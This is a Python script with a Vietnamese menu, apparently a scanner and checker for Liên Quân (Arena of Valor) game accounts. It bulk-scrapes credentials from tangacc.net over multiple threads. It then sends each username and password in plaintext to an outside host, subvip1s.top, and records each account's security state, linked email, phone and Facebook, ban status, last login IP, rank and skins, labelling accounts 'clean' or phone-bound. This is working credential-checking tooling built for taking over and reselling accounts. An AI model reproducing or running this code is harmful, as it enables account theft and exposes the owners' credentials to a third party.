import requests
import threading
import time
import sys
from concurrent.futures import ThreadPoolExecutor

HEADERS = {
    "authority": "tangacc.net",
    "accept": "*/*",
    "accept-language": "en-US,en;q=0.9",
    "referer": "https://tangacc.net/",
    "sec-fetch-dest": "empty",
    "sec-fetch-mode": "cors",
    "sec-fetch-site": "same-origin",
    "sec-gpc": "1",
    "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/109.0.0.0 Safari/537.36"
}

CHECK_API = "https://subvip1s.top/check"
lock = threading.Lock()

def save_line(filepath, line):
    with lock:
        with open(filepath, "a", encoding="utf-8") as f:
            f.write(line + "\n")

# ===== SCAN ACC =====

def get_token(session):
    r = session.get("https://tangacc.net/token.php", headers=HEADERS, timeout=15)
    r.raise_for_status()
    return r.text.strip()

def get_account(session, token):
    headers = {**HEADERS, "content-type": "application/x-www-form-urlencoded", "origin": "https://tangacc.net"}
    r = session.post("https://tangacc.net/get_lq_acc.php", headers=headers, data={"token": token}, timeout=15)
    r.raise_for_status()
    return r.text.strip()

def scan_one(index, output_file):
    try:
        session = requests.Session()
        token = get_token(session)
        acc = get_account(session, token)
        if not acc or acc.startswith("WAIT|"):
            print(f"[{index}] WAIT -> {acc}")
            return
        save_line(output_file, acc)
        print(f"[{index}] OK -> {acc}")
    except Exception as e:
        print(f"[{index}] ERROR -> {e}")

def scan_acc():
    try:
        count = int(input("So luong acc can lay: "))
        output_file = input("File xuat (Enter = acc.txt): ") or "acc.txt"
    except ValueError:
        print("So khong hop le!")
        return

    print(f"Bat dau lay {count} acc -> {output_file}")
    with ThreadPoolExecutor(max_workers=15) as executor:
        for i in range(1, count + 1):
            executor.submit(scan_one, i, output_file)
            time.sleep(0.1)
    print(f"Hoan thanh! Da ghi vao {output_file}")

# ===== CHECK ACC =====

def format_result(user, passwd, data):
    r = data.get("result", {})
    aov = r.get("aov_skins", {})
    rov = r.get("rov_th", {})

    def yn(v):
        return "Yes" if v else "No"
    def yn_upper(v):
        return "YES" if v else "NO"

    email = yn(r.get("email_verified", False))
    sdt = f"Yes [{r.get('masked_phone', '')}]" if r.get("mobile_bound") else "No"
    fb = yn_upper(r.get("fb_linked", False))
    cccd = yn(r.get("_acct_sec_ok", False))
    authen = yn(rov.get("tg_is_verified", False))
    pw_set = yn(r.get("password_set", False))

    ip = r.get("last_session_ip", "")
    cc = r.get("country_code", "")
    lst = r.get("last_session_time", "")
    garena_ip = f"{ip}[{cc}] {lst}" if ip else "Unknown"

    anime_list = aov.get("anime_list", [])
    other_list = aov.get("other_list", [])
    anime_str = f"Anime({aov.get('anime', len(anime_list))})={', '.join(anime_list) if anime_list else 'No'}"
    other_str = f"Other({aov.get('other', len(other_list))})={', '.join(other_list) if other_list else 'No'}"

    tinh_trang = "Acc Dinh SDT" if r.get("mobile_bound") else "Acc Sach"

    parts = [
    f"{user}:{passwd}",
    f"UID={r.get('uid', '')}",
    f"Region={r.get('region', '')}",
    f"Country={r.get('country', '')}",
    f"Số={r.get('shells', 0)}",
    f"Email={email}",
    f"SĐT={sdt}",
    f"Pass={pw_set}",
    f"FB={fb}",
    f"BAN={r.get('aov_banned', 'NO')}",
    f"Đ.nhập={r.get('last_login', '')}",
    f"Tạo GR={r.get('garena_created', '')}",
    f"GarenaIP={garena_ip}",
    f"LQ={passwd}",
    f"Server={r.get('aov_server', '')}",
    f"Rank={r.get('aov_rank', '')}",
    f"Lv={r.get('aov_level', '')}",
    f"Ngày ĐK={r.get('aov_reg_time', '')}",
    f"Skin={aov.get('total_skins', 0)}",
    f"Tướng={aov.get('total_champs', 0)}",
    f"QH={aov.get('cp', 0)}",
    f"CCCD={cccd}",
    f"Authen={authen}",
    anime_str,
    other_str,
    f"Tình Trạng={tinh_trang}",
]
    return " | ".join(parts)

def check_one(user, passwd, output_file):
    try:
        r = requests.get(CHECK_API, params={"user": user, "pass": passwd}, timeout=30)
        print(r.text)
        r.raise_for_status()
        data = r.json()

        if not data.get("ok") or not data.get("concacs"):
            print(f"[{user}] FAIL -> {data.get('status', 'unknown')}")
            return

        line = format_result(user, passwd, data)
        save_line(output_file, line)
        print(f"[{user}] OK")
    except Exception as e:
        print(f"[{user}] ERROR -> {e}")

def check_acc():
    input_file = input("File acc can check (user|pass moi dong): ")
    output_file = input("File xuat (Enter = checked.txt): ") or "checked.txt"

    try:
        with open(input_file, "r", encoding="utf-8") as f:
            lines = [l.strip() for l in f if l.strip()]
    except FileNotFoundError:
        print(f"Khong tim thay file {input_file}")
        return

    print(f"Dang check {len(lines)} acc -> {output_file}")
    with ThreadPoolExecutor(max_workers=15) as executor:
        for i, line in enumerate(lines, 1):
            if "|" not in line:
                print(f"[{i}] Bo qua: {line}")
                continue
            user, passwd = line.split("|", 1)
            executor.submit(check_one, user.strip(), passwd.strip(), output_file)
            time.sleep(0.1)
    print(f"Hoan thanh! Da ghi vao {output_file}")

# ===== MENU =====

def menu():
    while True:
        print("\n" + "=" * 35)
        print("  SCAN LIEN QUAN")
        print("=" * 35)
        print("1. Scan acc tu tangacc.net")
        print("2. Check acc tu file")
        print("0. Thoat")
        print("-" * 35)
        choice = input("Chon: ").strip()

        if choice == "1":
            scan_acc()
        elif choice == "2":
            check_acc()
        elif choice == "0":
            print("Tam biet!")
            break
        else:
            print("Lua chon khong hop le!")

if __name__ == "__main__":
    menu()
